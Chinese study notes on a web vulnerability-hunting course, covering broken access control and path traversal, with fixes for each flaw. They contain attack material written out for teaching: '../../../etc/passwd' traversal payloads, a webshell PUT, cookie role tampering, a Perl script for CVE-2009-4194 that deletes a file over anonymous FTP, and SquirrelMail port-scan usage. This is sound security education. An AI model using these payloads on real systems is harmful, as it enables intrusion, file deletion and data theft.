---
title: Web 漏洞挖掘实战
source: "Web 漏洞挖掘实战.pdf"
author: "王昊天"
tags:
  - 安全
  - Web安全
  - 漏洞挖掘
  - 渗透测试
  - 复习笔记
date: 2026-09-23
type: review-note
pages: 464
status: 精读完成
rating: 核心必复习
source_chars: 315468
---

# Web 漏洞挖掘实战

> [!abstract] 全局主线（合上书后先回忆这一张图）
> 本课程（极客时间《Web 漏洞挖掘实战》，作者王昊天，2021-12 ~ 2022-04）以 **OWASP Top 10 2021** 为骨架，逐条拆解 Web 应用最常见的风险类别，并为每一类风险给出统一的五段式分析法：
> **原理 → 触发条件 → 攻击载荷（payload）→ 检测/利用步骤 → 修复方案**。
>
> 全书可以切成七大块：
> 1. **访问控制与权限边界**（讲 01-05）：失效的访问控制、路径穿越、敏感数据泄露、权限不合理、**CSRF**；
> 2. **密码学与随机性**（讲 06-11）：加密失败、弱编码、**数字证书**、密码算法问题、弱随机数、加盐；
> 3. **注入与自动化**（讲 12-20）：**SQL注入** 原理与技战法、sqlmap 四讲（设计思路 / 架构 / 核心实现 / 核心功能）、命令注入、**失效的输入检测与 WAF 及绕过**；
> 4. **前端攻防与内容注入**（讲 21-24）：**XSS** 三讲（是什么 / 有什么危害 / 怎么检测与防御）、资源注入（XXE）；
> 5. **业务逻辑、信息暴露与账户体系**（讲 25-27）：业务逻辑漏洞、包含敏感信息的报错、用户账户安全（OAuth / 访问控制 / 身份验证）；
> 6. **配置、会话与组件供应链**（讲 28-32）：安全配置错误（Apache / Nginx / Tomcat）、Session 与 Cookie、HTTP Header 安全标志、易受攻击和过时的组件（DevSecOps）、软件和数据完整性故障（SolarWinds）；
> 7. **SSRF 与自动化 / 智能攻防**（讲 33-36）：**SSRF**、Crawler vs Fuzzing（DAST）、低代码驱动的渗透工具积累、个性化智能攻防平台。
>
> 一句话记住作者的立场：**"好奇心"在安全领域是优点**——漏洞挖掘的本质是"用攻击者视角反推开发者假设"，而防御的本质是"把开发者的假设变成显式的、可审计的、默认拒绝的规则"。

> [!tip] 怎么复习这份笔记
> - 每一讲的笔记都按 **原理 / 触发条件 / 载荷 / 步骤 / 修复** 五段组织，复习时遮住"步骤"和"修复"两栏，只看原理+载荷能否复现推理链。
> - 带 `pXX` 的标题是原书页码，**想不起细节时直接翻原页**。
> - 所有标 `> [!warning]` 的都是作者强调的"安全误区/反直觉结论"，是面试与实战里最容易踩的坑。
> - 所有代码块、payload、CVE 编号、版本号、端口号均**原样保留**，不做"美化"。

> [!info] 关于语料形态的说明
> 本笔记的源语料是课程 PDF 的纯文本抽取版（464 页，含大量 `上一篇/下一篇` 导航残留与精选留言）。笔记只整理**正文讲解部分**；留言区有价值的作者回复（如对工具的补充、对方案的修正）会以 `> [!note]` 形式并入对应章节。
> 课程配套实战靶场为 **MiTuan**（作者给出的访问地址：`mituan.zone`），大量漏洞复现（CVE-2009-4194、CVE-2021-42013、CVE-2010-1637 等）都基于该靶场或源码编译环境。

---

## 目录概览（36 讲 + 1 篇导读）

| 篇 | 讲 | 标题 | 页码 | 风险类别（OWASP Top 10 2021 映射） |
|---|---|---|---|---|
| 一 | 01 | 失效的访问控制：攻击者如何获取其他用户信息？ | p1 | A01 Broken Access Control |
| 一 | 02 | 路径穿越：你的 Web 应用系统成了攻击者的资源管理器？ | p10 | A01（目录穿越） |
| 一 | 03 | 敏感数据泄露：攻击者如何获取用户账户？ | p22 | A02 Cryptographic Failures（非技术性泄露） |
| 一 | 04 | 权限不合理：攻击者进来就是 root 权限？ | p32 | A01 / 最小权限原则 |
| 一 | 05 | CSRF：为什么用户的操作他自己不承认？ | p41 | A01（跨站请求伪造） |
| 二 | 06 | 加密失败：使用了加密算法也会被破解吗？ | p52 | A02 |
| 二 | 07 | 弱编码：程序之间的沟通语言安全吗？ | p64 | A02（编码/转义） |
| 二 | 08 | 数字证书：攻击者可以伪造证书吗？ | p76 | A02 / A07 |
| 二 | 09 | 密码算法问题：数学知识如何提高代码可靠性？ | p91 | A02 |
| 二 | 10 | 弱随机数生成器：攻击者如何预测随机数？ | p104 | A02 |
| 二 | 11 | 忘记加"盐"：加密结果强度不够吗？ | p121 | A02 |
| 三 | 12 | 注入（上）：SQL 注入起手式 | p139 | A03 Injection |
| 三 | 13 | 注入（下）：SQL 注入技战法及相关安全实践 | p150 | A03 |
| 三 | 14 | 自动化注入神器（一）：sqlmap 的设计思路解析 | p163 | 工具 |
| 三 | 15 | 自动化注入神器（二）：sqlmap 的设计架构解析 | p183 | 工具 |
| 三 | 16 | 自动化注入神器（三）：sqlmap 的核心实现拆解 | p197 | 工具 |
| 三 | 17 | 自动化注入神器（四）：sqlmap 的核心功能解析 | p206 | 工具 |
| 三 | 18 | 命令注入：开发的 Web 应用为什么成为了攻击者的 bash？ | p217 | A03 |
| 三 | 19 | 失效的输入检测（上）：攻击者有哪些绕过方案？ | p231 | A03 |
| 三 | 20 | 失效的输入检测（下）：攻击者有哪些绕过方案？ | p241 | A03 |
| 四 | 21 | XSS（上）：前端攻防的主战场 | p258 | A03 |
| 四 | 22 | XSS（中）：跨站脚本攻击的危害性 | p269 | A03 |
| 四 | 23 | XSS（下）：检测与防御方案解析 | p282 | A03 |
| 四 | 24 | 资源注入：攻击方式为什么会升级？ | p290 | A03 |
| 五 | 25 | 业务逻辑漏洞：好的开始是成功的一半 | p301 | A04 Insecure Design |
| 五 | 26 | 包含敏感信息的报错：将安全开发标准应用到项目中 | p309 | A05 Security Misconfiguration |
| 五 | 27 | 用户账户安全：账户安全体系设计方案与实践 | p319 | A07 Identification & Authentication Failures |
| 六 | 28 | 安全配置错误：安全问题不只是代码安全 | p349 | A05 |
| 六 | 29 | Session 与 Cookie：账户体系的安全设计原理 | p364 | A07 |
| 六 | 30 | HTTP Header 安全标志：协议级别的安全支持 | p376 | A05 |
| 六 | 31 | 易受攻击和过时的组件：DevSecOps 与依赖项安全检查 | p387 | A06 Vulnerable & Outdated Components |
| 六 | 32 | 软件和数据完整性故障：SolarWinds 事件的幕后黑手 | p398 | A08 Software & Data Integrity Failures |
| 七 | 33 | SSRF：穿越边界防护的利刃 | p404 | A10 SSRF |
| 七 | 34 | Crawler VS Fuzzing：DAST 与机器学习 | p413 | 工具/方法论 |
| 七 | 35 | 自动化攻防：低代码驱动的渗透工具积累 | p421 | 工具/工程化 |
| 七 | 36 | 智能攻防：构建个性化攻防平台 | p434 | 工程化/平台化 |
| **附录** | **导读** | **解读 OWASP Top 10 2021**（PDF 中位于 p454-p462） | **p454** | 总纲：十项风险 + 落地六步 |

> [!note] 结构说明
> 原书为 36 讲连载 + 1 篇导读，**没有"篇"这一级**。本笔记按风险主题把它们归为**七篇 + 一个附录**（`##` 层），仅用于复习时分区，**讲（`###`）与讲内小节（`####`/`#####`）严格沿用原书编号与顺序，未做任何合并或跳过**。
> 需要注意：**导读在 PDF 中排在全书末尾（p454-p462）**，但内容上是全书总纲，本笔记按原书页码顺序放在最后，阅读时建议**先看导读再看正文**。

---

## 第一篇 访问控制与权限边界（讲 01-05，p1-p51）

> [!abstract] 本篇主线
> 这一篇回答一个问题：**"一个已登录（甚至未登录）的用户，为什么能看到/修改他不该碰的东西？"**
> 五讲分别覆盖了五种不同的"边界失守"：
> - 讲 01：**策略层**失守——系统压根没做权限判断（越权、元数据操纵、CORS 误配）；
> - 讲 02：**路径层**失守——文件名由外部输入拼接，导致目录逃逸（**路径穿越**）；
> - 讲 03：**输出层**失守——系统没泄密，但"回显"把内部状态卖给了攻击者（**敏感数据泄露**）；
> - 讲 04：**运行环境层**失守——应用跑在 root 上，一个中危漏洞被放大成 RCE（最小权限原则）；
> - 讲 05：**信任层**失守——服务端把"浏览器自动带上的凭证"当成了"用户本人意愿"（**CSRF**）。
>
> 复习时的抓手：**每种边界失守都有一条"开发者隐含假设"**，把假设写出来，攻击面就出来了。

---

### 01 失效的访问控制：攻击者如何获取其他用户信息？（p1）

> [!tip] 本讲定位
> 2021 年 OWASP Top 10 **排行第一**的风险类别（A01:2021 - Broken Access Control）。作者强调：访问控制"不仅是安全建设的一部分，更是产品功能的一个组成部分"。
> 本讲最值钱的产出是把"意外的代理访问"抽象成了数学模型 `A && B && ( C || D )`——**这是全书反复出现的"用数学描述漏洞"方法论的第一处示范**。

#### 什么是访问控制（p2）

| 维度 | 内容 |
|---|---|
| 定义 | 一种策略：在该策略控制下，**用户的操作不能逾越预设好的权限边界** |
| 失效后果 | 未认证信息泄露、内部数据篡改、数据删除、越权操作 |
| 本质 | 把"谁能对什么资源做什么操作"从隐式假设变成显式判断 |

作者给出的三个"简单攻击场景"，对应三种典型用户心态：

| 场景 | 用户 | 结果 |
|---|---|---|
| 直接通过 URL 跳过认证界面 | 脾气暴躁的用户 | 绕过认证流程 |
| 通过找回密码登入了别人的账户 | 健忘的用户 | 账户接管 |
| 想玩一下 API，意外访问到他人信息 | 好奇的用户 | 水平越权 |
| 心怀不轨，获取管理员账户 | 专业黑客 | 垂直越权/提权 |

> [!note] 关键结论：失效的访问控制通常有 7 种类型（p2-p4）
> 原文列举了 6 条明确的"类型"（第 1 条是总述"违背最小权限原则或默认拒绝原则"），实操上可按下表记忆：

#### 七类典型失效场景（p2-p4）

| # | 失效类型 | 触发条件 | 载荷 / 示例 | 修复要点 |
|---|---|---|---|---|
| 1 | 违背**最小权限原则**或**默认拒绝原则** | 应用把本应授予特定角色/用户的特殊权限开放给了普通用户 | — | 默认拒绝：未被显式允许即拒绝 |
| 2 | 修改 URL / 内部程序状态 / HTML 页面 / 用工具改 API 请求 | 服务端只校验"登录态"，不校验"资源归属" | `https://example.com/app/accountInfo?acct=notmyacct` | 对每个资源做归属校验（水平越权检查） |
| 3 | 通过**唯一 ID** 预览或修改他人账户数据 | 直接暴露可枚举的业务 ID | `https://example.com/order/?order_id=2021102617429999` | 用不可枚举 ID（UUID）或服务端映射；校验归属 |
| 4 | 未做访问控制地开放 `POST/PUT/DELETE` | Web 容器开启了写方法 | `put /root/Desktop/shell.php` | 关闭不必要的 HTTP 方法；对 PUT/DELETE 做严格鉴权与路径白名单 |
| 5 | 通常意义上的**提权** | 未登录用户执行登录态操作 / 普通用户执行管理员操作 | `https://example.com/app/getappInfo` → `https://example.com/app/admin_getappInfo` | 每个接口独立鉴权；禁止靠"路径命名"区分权限 |
| 6 | **元数据操纵**（JWT / Cookie） | 身份或角色信息放在客户端可篡改的载体里 | `Cookie: role=user` → `Cookie: role=admin` | 服务端 Session 保存状态；JWT 签名校验 + 服务端角色查询 |
| 7 | **CORS 误配置** | 反射 Origin 且允许携带凭证 | `add_header "Access-Control-Allow-Origin" $http_origin;`<br>`add_header "Access-Control-Allow-Credentials" "true";` | 白名单 Origin；不要反射 `$http_origin` |

**问题代码（Java，SQL 层直接使用未验证数据）**：

```java
pstmt.setString(1, request.getParameter("acct"));
ResultSet results = pstmt.executeQuery();
```

```text
https://example.com/app/accountInfo?acct=notmyacct
```

> [!warning] 易错点 1：参数"格式合法"≠"访问合法"
> 这是全书反复强调的难点。作者在第 03 讲留言回复中点破：**现有安全工具很难检测越权，主要难点是难以判断数据合法性，因为数据格式并没有错误**。
> 换句话说：WAF、参数校验（类型/长度/正则）全都拦不住越权，**越权只能靠"业务逻辑层的归属判断"来防**。这也是作者在课程后半部分要自建"个性化智能安全检测平台"的动机。

> [!warning] 易错点 2：`PUT` 方法不只是"文件上传漏洞"的入口
> `HTTP PUT` 最早目的是文件管理，可以对服务器中的文件实现更改删除的更新操作。原文提到：在支持 PUT 方法的环境中，可上传 Webshell 进行提权。
> 修复不是"禁用 PUT"一刀切，而是**若必须启用，则对该方法涉及的文件资源做好严格的访问权限控制**。

> [!warning] 易错点 3：CORS 反射 Origin 是"双重失效"
> `Access-Control-Allow-Origin: $http_origin` 加上 `Access-Control-Allow-Credentials: true`，意味着**信任任何网站**，攻击者站点可以跨域读取受害者的隐私数据。
> 注意二者必须同时存在才构成完整的凭据型跨域读取；单独反射 Origin 只能读取不需凭证的响应。

#### 案例实战：意外的代理访问（p4）

**原理**：一个应用从输入流组件接收外部请求/消息/命令，**没有经过有效的请求源处理**就被转发到"应用控制范围之外的某个资产"，此时应用沦为攻击者访问内网的**代理/中间人**。

作者的比喻：同学托你把蛋糕转交给妹妹，你到家后没做任何说明就给了妹妹，妹妹以为蛋糕是你买的——**"转发方没声明代理身份"造成了误解**。

**危害**：
1. 直接绕过访问控制（如防火墙）；
2. 隐蔽恶意请求源信息——攻击请求看起来像是来自**应用自身**而非真实攻击者。

> [!note] 关键结论：代理/转发类漏洞的判定模型（p5）
> 原文用公式描述：**只有在 `A && B && ( C || D )` 的情况下，消息转发或代理功能才会成为安全漏洞**。

###### 漏洞存在的四个条件（p5）

| 条件 | 内容 |
|---|---|
| **A** | 应用本身的权限 与 用户可操纵的输入流组件所属权限 **不同** |
| **B** | 攻击者**不能直接**发送请求到最终目标资产 |
| **C** | 攻击者能创建被转发的请求，且该请求指向**未授权访问的域名、端口、IP 或服务** |
| **D** | 请求指向的是**已授权服务**，但请求内部包含**未授权的指令、资源** |

判定式：`A && B && ( C || D )`

> [!question] 自测：为什么"A"是必要条件？
> 如果应用自身权限与被操纵组件的权限完全一致，攻击者即便能转发，也只能访问"应用本来就能访问的东西"，没有产生**权限增益**（privilege amplification），因此不构成新的安全边界突破。

###### CVE-2010-1637：把 SquirrelMail 变成 Nmap 扫描器（p5-p7）

| 属性 | 值 |
|---|---|
| CVE | `CVE-2010-1637` |
| 影响版本 | **SquirrelMail 1.4.20 及更早版本** |
| 发生点 | `Mail Fetch` 组件（SquirrelMail 的**默认组件**，因此影响面很大） |
| 后果 | 经过认证的远程用户可绕过防火墙限制，将 SquirrelMail 当作 proxy 扫描内网 |
| 关键函数 | PHP `fsockopen()` |

`mail_fetch` 组件目录结构（原文原样保留）：

```text
hunter@HunterdeiMac > ~/Downloads/squirrelmail-1.4.20/plugins > tree mail_fetch
mail_fetch
├── README
├── class.POP3.php
├── fetch.php
├── functions.php
├── index.php
├── options.php
└── setup.php

0 directories, 7 files
```

**脆弱代码（class.POP3.php 片段）**——注意原文中老师加的注释：

```php
if (!isset($port) || !$port) {$port = 110;}
   if(!empty($this->MAILSERVER))
   $server = $this->MAILSERVER;
   if(empty($server)){
     $this->ERROR = "POP3 connect: " . _("No server specified");
     unset($this->FP);
     return false;
   }
   // 老师加的注释
   // 此处缺乏对于服务器IP及端口号的检查
   $fp = @fsockopen("$server", $port, $errno, $errstr);
   if(!$fp) {
     $this->ERROR = "POP3 connect: " . _("Error ") . "[$errno] [$errstr]";
     unset($this->FP);
     return false;
   }
```

**为什么这段代码能当端口扫描器用**——三个技术细节（p6）：

1. **服务端先返回 Banner 的服务（如 SSH）**：通过对 TCP 服务的 Banner 信息抓取，可以了解目标资产提供的 Service；
2. **客户端先发送消息的服务（如 HTTP）**：POP3 对象在建立完 TCP 三次握手之后会进入阻塞状态，通过 `fgets()` 函数设置**硬编码超时时间**，可以判断目标端口是否开放；
3. **请求需要 Cookie**：由于 `mail_fetch` 仅支持 POST 方式认证，请求以账户为前置条件发送，所以 Cookie 也是需要的。

**利用工具用法（原文给出的命令行与参数说明，原样保留）**：

```text
./squirrel-nmap [Target] [IP] [TCP_PORT] [Cookie]
- Target suqiremail的URL地址，如http://target.com/sqm/
- IP 待扫描的IP地址
- TCP_PORT 尝试探测的TCP端口号
- Cookie 经过认证的Cookie
```

**实际执行与输出**：

```text
./squirre-nmap "http://target.com/squirrelmail-1.4/" 192.168.1.4 22 "key=dTPc00
Fetching from 192.168.1.4:22
Oops, POP3 connect: Error [SSH-2.0-OpenSSH_5.1p1 Debian-3]
```

> [!warning] 原文笔误（显式标注，不做圆场）
> 1. 用法说明中程序名为 `./squirrel-nmap`，而实际执行示例中写成 `./squirre-nmap`（少一个 `l`）；
> 2. 参数说明里写 `suqiremail`（拼写倒置）；
> 3. 示例中 Cookie 值 `"key=dTPc00` 缺少结尾的右引号。
> 三者均为原文排版/笔误，不影响原理理解。

> [!info] 建议复习原书图表：第 7 页 - "汽车人"变形后的完整功能设计图
> 一句话概括：该图把 SquirrelMail 的 `mail_fetch` 组件重画为"攻击者 → SquirrelMail(POP3 代理) → 内网任意 IP:Port"的三段链路；
> 核心结论是**代理能力的判定与"目标是否授权"无关，只与"应用是否校验转发目标"有关**——只要缺这个校验，正常功能即刻降级为内网扫描器。

> [!note] 方法论提炼：作者在本讲给出的"漏洞挖掘起手式"
> 原文 p9：**"在漏洞挖掘过程中，作为安全或者开发人员，我们要先对待挖掘的漏洞有清晰的认知，对于一些稍复杂的逻辑漏洞最好能够进行清晰的数学描述。"**
> 这套方法论在全书中反复使用：把模糊的"感觉这里有洞"翻译成可判定的条件表达式（如本讲的 `A && B && (C||D)`）。

#### 安全建设方案：五条访问控制设计原则（p7-p9）

| # | 原则 | 具体内容 | 为什么 |
|---|---|---|---|
| 1 | **优先开始设计访问控制体系** | 访问控制应被设置在非常优先的位置；若用成熟框架，必须确保能满足未来的定制化需求 | 起步阶段相对简单，但会**随着功能点增多快速复杂化** |
| 2 | **强制所有请求经过访问控制检查** | 开发一个访问控制检查层（Layer），确保所有请求都经过它；如 Java 的 `filter` | 靠"每个接口自己记得判权"必然漏 |
| 3 | **默认拒绝** | 只要请求没有被指明是被允许的，那么它就是被拒绝的 | 最简单也最有效的策略 |
| 4 | **不要硬编码角色**（用权限/属性/功能为核心的编码模型） | 见下方代码对比 | Role-Based 有 4 类固有风险 |
| 5 | **记录所有的访问控制类事件** | 所有访问控制失效都应有完整记录 | 这些事件很可能是恶意用户在**试探系统漏洞的线索** |

**反例（Role-Based，不推荐）**：

```java
if (user.hasRole("admin") || user.hasRole("Manager")) {
 deleteAccount();
}
```

**正例（以权限/功能为核心，推荐）**：

```java
if (user.hasAccess("DELETE_ACCOUNT")) {
 deleteAccount();
}
```

> [!warning] Role-Based 编码模型的四类风险（p8，高频考点）
> 1. **脆弱**：由于这种编码自身的特性非常脆弱，很容易出现检查错误或者检查缺失；
> 2. **多租户不友好**：很容易出现用户角色一致但是权限不一致的情况；
> 3. **无法适配横向/数据级控制**：Role-Based 编码模型无法适配包括以数据为核心的以及横向访问控制；
> 4. **难审计**：当代码量攀升、访问权限控制点变多时，访问控制策略的审计和验证非常困难。

> [!note] 留言补充（作者回复，p10-p11）
> 有读者提出："以属性或者功能为核心的访问控制编码模型，还要有专门的模块来判断用户是否有某个功能的访问权限。在能连接服务器的情况下，服务器可以做这种判断。但如果是在 APP 上，而且有可能离线的使用环境中，Role-Based 反而比较方便一些。"
> **作者回复认同**："核心还是重客户端 or 轻客户端实现，视场景化不同一定有更适合的方案。"
> → 结论：**不要教条化地用权限模型取代角色模型**，离线/客户端场景下角色模型仍有价值。

#### 总结与思考题（p9-p10）

**典型失效场景回顾**：① 系统实现过程中违背最小权限原则；② 修改 API 参数实现越权；③ 提供唯一 ID 给用户预览数据；④ 未对 PUT、DELETE 防范进行限制；⑤ 元数据（JWT、Cookie）操纵；⑥ CORS 误配置。

**安全建设建议回顾**：① 优先设计访问控制体系；② 强制所有请求经过访问控制检查；③ 采用默认拒绝原则；④ 采取以权限为核心的编码原则；⑤ 记录所有访问控制类事件。

> [!question] 思考题（原文）
> 除了本讲提到的风险种类，访问控制失效你还能想到哪些风险类型呢？
>
> 提示方向（笔记补充）：**水平越权 vs 垂直越权**是第 04 讲留言中读者提出的分类法——"通过修改参数例如 id 等获取其他敏感数据"，作者未在该处展开，本讲也未出现这两个词。

---

### 02 路径穿越：你的 Web 应用系统成了攻击者的资源管理器？（p10）

> [!tip] 本讲定位
> 用"勇者绕道进城堡找暗门"做隐喻：**路径穿越 = 找到了城堡地板下的那扇暗门**。
> 复习要点：本讲的价值在于**四种过滤方案（无过滤 / 黑名单 / 白名单 / 前端限制）全部被逐个绕过**，是"输入过滤为什么难做对"的最佳教材。

#### 什么是路径穿越（p13）

| 维度 | 内容 |
|---|---|
| 定义 | 系统中某个功能组件**使用外部输入来构建文件名**，该文件名用于定位受限目录内的文件；若文件名中**包含特殊元素且未合理过滤**，路径就会被解析到受限目录之外 |
| 核心符号 | `..` 与 `/`；最常见组合 `../`（在操作系统中被解析为**上级目录**） |
| 分类 1 | **相对路径穿越**——依赖 `../` 逐级上跳 |
| 分类 2 | **绝对路径穿越**——直接给出绝对路径，如 `/usr/local/bin` |
| 类比 | 能访问到什么"宝藏"，取决于"地道"通往何处 |

> [!note] 关键结论
> 路径穿越的**根因不是"没有过滤"，而是"过滤发生在错误的抽象层"**：过滤的是字符串，而真正需要约束的是**解析后的规范路径（canonical path）**。所有黑名单/白名单/前端检查的绕过，本质上都是"字符串通过了检查，但规范路径越界了"。

#### 四类典型攻击场景（p13-p16）

###### 场景 1：完全未验证输入（p13-p14）

```perl
my $dataPath = "/users/example/profiles";
my $username = param("user");
my $profilePath = $dataPath . "/" . $username;
// 这里是老师写的注释
// 并没有对用户传入的username参数进行验证
open(my $fh, "<$profilePath") || ExitError("profile read error: $profilePath");
print "<ul>\n";
while(<$fh>) {
   print "<li>$_</li>\n";
}
print "</ul>\n";
```

- 正常访问路径：`/users/example/prfiles/hunter`
- 攻击者提供的 `user` 参数：`../../../etc/passwd`
- 拼接后得到：`/users/example/profiles/../../../etc/passwd ==> /etc/passwd`

> [!warning] 原文笔误（显式标注）
> 正常路径原文写作 `/users/example/prfiles/hunter`（`prfiles`，少一个 `o`），而代码中的 `$dataPath` 与拼接示例均为 `profiles`。**原文此处拼写不一致**，以代码中的 `profiles` 为准。

###### 场景 2：黑名单过滤被绕过（p14）

```perl
my $username = GetUntrustedInput();
// 这里是老师写的注释
// 黑名单方式过滤
// 对username的过滤不严格
$username = ~ s/\.\.\///;
my $filename = "/home/user/" . $username;
ReadAndSendFile($filename);
```

- 过滤效果：`../../../etc/passwd => /home/user/../../etc/passwd`
- **绕过原因**：过滤代码中**没有使用 `/g` 全局匹配符**，因此仅仅过滤掉了参数中出现的**第一个** `../` 字符
- 结论：攻击者仍然可以通过**多层拼接**实现攻击（多写几个 `../` 即可）

> [!warning] 高频易错点：正则替换缺 `/g`
> Perl 的 `s/\.\.\///` 只替换**一处**匹配。正确写法应为 `s/\.\.\///g`。
> 更根本的问题是：**黑名单本身就是错的方向**——正常化（canonicalize）后再判断前缀才是正解。

###### 场景 3：白名单（前缀检查）被绕过（p14-p15）

```java
String path = getInputPath();
// 这里是老师写的注释
// 白名单方式过滤
// 对path的限制不够严格
if (path.startsWith("/safe_dir/"))
{
   File f = new File(path);
   f.delete()
}
```

- 绕过载荷：`/safe_dir/../etc/passwd`
- **绕过原因**：`startsWith("/safe_dir/")` 是**字符串前缀检查**，不是路径规范化的祖先检查。`/safe_dir/../etc/passwd` 字符串上确实以 `/safe_dir/` 开头，但解析后落在 `/etc/passwd`

> [!warning] 反直觉结论
> **白名单也会失效**——只要白名单判断发生在"字符串层"而不是"规范路径层"。
> 正确做法：`File f = new File(path); String canonical = f.getCanonicalPath(); if (!canonical.startsWith("/safe_dir/")) reject;`

###### 场景 4：前端（上传组件）限制被绕过（p15-p16）

前端表单（把文件选择权交给浏览器，看似安全）：

```html
<form action="FileUploadServlet" method="post" enctype="multipart/form-data">
Choose a file to upload:
<input type="file" name="filename"/>
<br/>
<input type="submit" name="submit" value="Submit"/>
</form>
```

后端 `FileUploadServlet`（原文节选，注意老师加的注释）：

```java
public class FileUploadServlet extends HttpServlet {
   ...
   protected void doPost(HttpServletRequest request, HttpServletResponse respo
       response.setContentType("text/html");
       PrintWriter out = response.getWriter();
       String contentType = request.getContentType();
       // the starting position of the boundary header
       int ind = contentType.indexOf("boundary=");
       String boundary = contentType.substring(ind+9);
       String pLine = new String();
       String uploadLocation = new String(UPLOAD_DIRECTORY_STRING); //Constant
       // verify that content type is multipart form data
       if (contentType != null && contentType.indexOf("multipart/form-data") !
           // extract the filename from the Http header
           BufferedReader br = new BufferedReader(new InputStreamReader(reques
           ...
           pLine = br.readLine();
           String filename = pLine.substring(pLine.lastIndexOf("\\"), pLine.la
           ...
           // output the file to the local upload directory
           try {
               // 这里是老师写的注释
               // 攻击者可以修改Request中的filename进行攻击
               BufferedWriter bw = new BufferedWriter(new FileWriter(uploadLoc
               for (String line; (line=br.readLine())!=null; ) {
                   if (line.indexOf(boundary) == -1) {
                       bw.write(line);
                       bw.newLine();
                       bw.flush();
                   }
               } //end of for loop
               bw.close();
           } catch (IOException ex) {
               ...
           }
           // output successful upload response HTML page
       }
       // output unsuccessful upload response HTML page
       else
       {...}
   }
   ...
}
```

**两个缺陷**（原文明确指出）：
1. 没有对上传的**文件类型**进行检查（作者说明"这节课我们不探讨这个安全问题"，留到文件上传相关章节）；
2. 没有检查 `filename` 就直接进行了**路径拼接**。

**绕过方式**：攻击者只需通过 **Burp Suite、ZAP 等 Proxy 应用**对 Request 进行拦截并修改 `filename` 属性即可利用。

> [!info] 建议复习原书图表：第 15-16 页 - FileUploadServlet 处理流程代码
> 一句话概括：该图/代码展示"从 `Content-Type` 里切出 boundary → 读首行 → 截取 `filename` → 直接拼接 `uploadLocation` 写文件"的完整链路；
> 核心结论是 **`filename` 完全来自 HTTP 请求头，是可被代理工具任意改写的客户端输入**，任何基于它的路径拼接都等价于把文件系统写权限交给请求方（与 **文件上传绕过** 同源）。

#### 案例实战：CVE-2009-4194（p17）

| 属性 | 值 |
|---|---|
| CVE | `CVE-2009-4194` |
| 类型 | **目录穿越**漏洞 |
| 影响软件 | **Golden FTP Server 4.30 Free** 与 **Professional** 版本、**4.50** 版本（原文标注"未验证"） |
| 后果 | 攻击者可通过 **DELE 命令删除任意文件** |
| 靶场 | MiTuan 中的 CVE-2009-4194 靶机：Windows 7 系统，内置 Golden FTP Server 4.30，已预设 FTP 共享路径 |
| FTP 共享路径 | `C:\Users\sty\Desktop` |
| 被删目标 | `C:\Users\sty\test.txt` |

**利用脚本（Perl，原文原样保留）**：

```perl
use strict;
use Net::FTP
print "1";
my $ftp = Net::FTP->new("52.81.192.166", Debug => 1) || die $@;
$ftp->login("anonymous", "") || die $ftp->message;
$ftp->cwd("/Desktop/") || die $ftp->message;
# This deletes the file C:\Users\sty\test.txt
$ftp->delete("../test.txt");
$ftp->quit;
$ftp = undef;
```

**利用链条（3 步）**：
1. 建立 FTP 连接并以 `anonymous` 空口令登录（说明服务允许匿名访问）；
2. `cwd("/Desktop/")` 进入共享根目录 `C:\Users\sty\Desktop`；
3. `delete("../test.txt")` —— DELE 命令的参数未做路径规范化，向上级目录逃逸，删除 `C:\Users\sty\test.txt`。

> [!note] 关键结论
> 这里的"穿越"发生在 **FTP 协议命令参数**（DELE）里，而不是 HTTP 参数里——**路径穿越是"文件名由外部输入构建"这一类问题的统称，和具体协议无关**。HTTP、FTP、SMB、本地 CLI 工具都会中招。

#### 防御方案：编码 / 架构 / 防御三阶段（p18）

| 阶段 | # | 措施 |
|---|---|---|
| **编码实现阶段** | 1 | 假设所有输入都是恶意的，使用"**只接受已知的善意的**"输入检查策略，即使用定义清晰且严格的参数格式 |
| | 2 | 输入都应被解码为程序内部的处理格式，并确保在应用系统中**没有被二次解码**，防止攻击者通过编码或二次编码绕过 |
| | 3 | 如果可能，为用户提供选项或通过**应用系统内部 ID 映射**的方式访问对象，例如 `ID 1` 对应 `info.txt` |
| | 4 | 确保 Error Message **只包含最小必要信息**，避免过于详细的信息展示，防止攻击者获取系统相关信息 |
| **架构设计阶段** | 1 | 确保所有客户端发生的安全检查，**都在服务端完成第二次检查**（防止客户端检查被绕过） |
| | 2 | 使用**成熟的库或者框架**，使开发者更容易规避这种特定类型的风险 |
| **防御建设阶段** | 1 | 使用可防御此类攻击的**应用层防火墙**（在应用系统漏洞无法修复时尤其有效） |
| | 2 | 使用**最小权限**运行应用系统；如果可能，创建**独立的受限账户**用于应用系统运行 |
| | 3 | 使用**沙箱环境**运行应用系统，做好进程和系统之间的边界隔离 |

> [!note] 三阶段防御的隐喻（原文 p19）
> - **编码实现阶段** = 一道道门禁关卡，只有城堡内部的人才能进入；
> - **架构设计阶段** = 从内到外落地安全检查，并可借鉴成熟的城堡设计方案；
> - **防御建设阶段** = 做好每个通道的隔离，确保没有任何一条通道能直接进入城堡核心区域。

> [!warning] 反直觉结论：二次解码（double decoding）
> 原文特别点出"确保在应用系统没有被二次解码"。典型绕过是把 `../` 写成 `%252e%252e%252f`（两次 URL 编码）：第一层解码后变成 `%2e%2e%2f`，若中间层又解一次就还原成 `../`。
> **校验必须在"最终使用的那个值"上做，而不是在中间某个解码快照上做。**

#### 总结与思考题（p19-p20）

**四类典型场景回顾**：① 未对用户输入做验证；② 黑名单检测绕过；③ 白名单检测绕过；④ 前端检测绕过。

**三阶段防御回顾**：① 对所有用户输入执行严格输入检查，确保不会出现二次解码绕过问题，并推荐使用内部 ID 映射的方式访问对象；② 使用成熟开发框架，并在客户端、服务端都执行安全检查；③ 使用沙箱环境运行应用系统，遵循最小权限原则，使用独立的受限权限账户，并在边界架设应用防火墙。

> [!question] 思考题（原文，含原文矛盾）
> 原文 p20 的思考题写的是："通过本节课的案例实战，你可以尝试自己复现 **CVE-2009-4053** 漏洞吗？"
> 但本讲正文中复现的漏洞编号为 **CVE-2009-4194**（Golden FTP Server）。
> **原文此处编号不一致，显式标注**。以正文的 `CVE-2009-4194` 为准，思考题中的 `CVE-2009-4053` 疑为笔误。

---

### 03 敏感数据泄露：攻击者如何获取用户账户？（p22）

> [!tip] 本讲定位
> 本讲开头引用歌德《浮士德》："**人只要奋斗就会犯错。**"——作者的解读是**"系统如人，是有生命力的"**，随着不断更新会出现新问题，有时候问题本身就是功能设计的一部分。
> 复习要点：本讲讲的是**"非技术性"的敏感数据泄露**——系统没被攻破，是系统自己把信息说出去了。

#### 什么是敏感数据泄露（p23）

